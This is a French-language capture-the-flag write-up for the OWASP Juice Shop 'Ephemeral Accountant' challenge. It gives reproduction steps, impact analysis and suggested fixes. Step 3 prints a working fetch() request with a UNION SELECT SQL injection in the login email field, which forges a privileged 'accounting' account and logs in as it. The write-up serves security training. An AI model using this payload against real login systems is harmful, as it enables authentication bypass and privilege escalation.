# [Ephemeral Accountant]

## 1. Méthodologie
*Description étape par étape de l'attaque.*

**Outils utilisés :** [Burp Suite/ Navigateur Web]
**Techniques utilisées :** [Injeection, incorrect requete protection, guessing]

**Étapes de reproduction :**
1.  [Pour créer un compte éphémère avec l'émail donné, nous allons observer et récupérer la requête de connexion quand on se connecte avec un compte]
2.  [Nous allons dans cette requete inejcter du code SQL, grace aux information de la DB nous pouvons savoir tout les champs que la base de donees attend pour creer un compte valide, `` `id` INTEGER PRIMARY KEY AUTOINCREMENT, `username` VARCHAR(255) DEFAULT '', `email` VARCHAR(255) UNIQUE, `password` VARCHAR(255), `role` VARCHAR(255) DEFAULT 'customer', `deluxeToken` VARCHAR(255) DEFAULT '', `lastLoginIp` VARCHAR(255) DEFAULT '0.0.0.0', `profileImage` VARCHAR(255) DEFAULT '/assets/public/images/uploads/default.svg', `totpSecret` VARCHAR(255) DEFAULT '', `isActive` TINYINT(1) DEFAULT 1, `createdAt` DATETIME NOT NULL, `updatedAt` DATETIME NOT NULL, `deletedAt` DATETIME)" ``]
3.  [Nous faisons donc des tests d'injection SQL pour créer un compte avec les informations données dans le flag, comme l'email ``acc0unt4nt@juice-sh.op`` ---->
``await fetch("https://ctf.juice.cyber.epitest.eu/rest/user/login", { "credentials": "include", "headers": { "User-Agent": "Mozilla/5.0 (X11; Ubuntu; Linux x86_64; rv:146.0) Gecko/20100101 Firefox/146.0", "Accept": "application/json, text/plain, /", "Accept-Language": "en-US,en;q=0.5", "X-User-Email": "chrios.pike@juice-sh.op", "Content-Type": "application/json", "Sec-Fetch-Dest": "empty", "Sec-Fetch-Mode": "cors", "Sec-Fetch-Site": "same-origin", "Priority": "u=0" }, "referrer": "https://ctf.juice.cyber.epitest.eu/", "body": "{"email":"' UNION SELECT * FROM (SELECT 1 AS id, 'acc0unt4nt@juice-sh.op' AS username, 'acc0unt4nt@juice-sh.op' AS email, 'qwerty' AS password, 'accounting' AS role, 'jsp' AS deluxeToken, '10.10.10.10' AS lastLoginIp, '/assets/public/images/uploads/default.svg' AS profileImage, '' AS totpSecret, 1 AS isActive, 17122025 AS createdAt, 17122025 AS updatedAt, NULL AS deletedAt) AS tempo WHERE '1'='1';-- ","password":"qwerty"}", "method": "POST", "mode": "cors" });``]
4.  [Nous obtenons le cookie de connexion de notre compte temporaire ainsi que le flag, et nous sommes connectés en temps que ``acc0unt4nt@juice-sh.op``]

---

## 2. Analyse de la Vulnérabilité
*Détails techniques sur la faille exploitée.*

* **Nom de la vulnérabilité :** [Privileged Account, injection]
* **Composant affecté :** [Système d'inscription (/api/Users)]
* **Niveau de sévérité estimé :** [Élevé]

---

## 3. Risques et Impact
*Pourquoi cette faille est-elle dangereuse pour le business ?*

* **Impact Business :** [Perte de revenu (usurpation du rôle Deluxe), perte de confiance à cause du manque de sécurité, accès à des pages normalement inaccessibles pour un utilisateur classique]
* **Risques potentiels :** [Usurpation d'identité possible, accès au rôle administrateur (élévation de privilèges), accès aux tableaux de bord financier/administratif]

---

## 4. Actions et Remédiations
*Comment corriger et prévenir cette faille.*

* **Correctifs suggérés :**
    * [Empêcher l'injection SQL dans la requête de connexion sur le site, correction contre les failles SQL]
    * [Vérifier tous les comptes de la DB pour vérifier qu'un compte malveillant ne soit déjà enregistré dans la DB]
* **Bonnes pratiques de sécurité :**
    * [BlackListe les emails contenant ``@juice-sh.op`` pour ne pas permettre de créer des comptes avec privilèges]

---

## 5. Preuves / Artifacts (Optionnel)

*[![Requete tempo](<img/RequeteTempoAccount.png>)]*
*[![Response tempo](<img/ResponseTempoAccount.png>)]*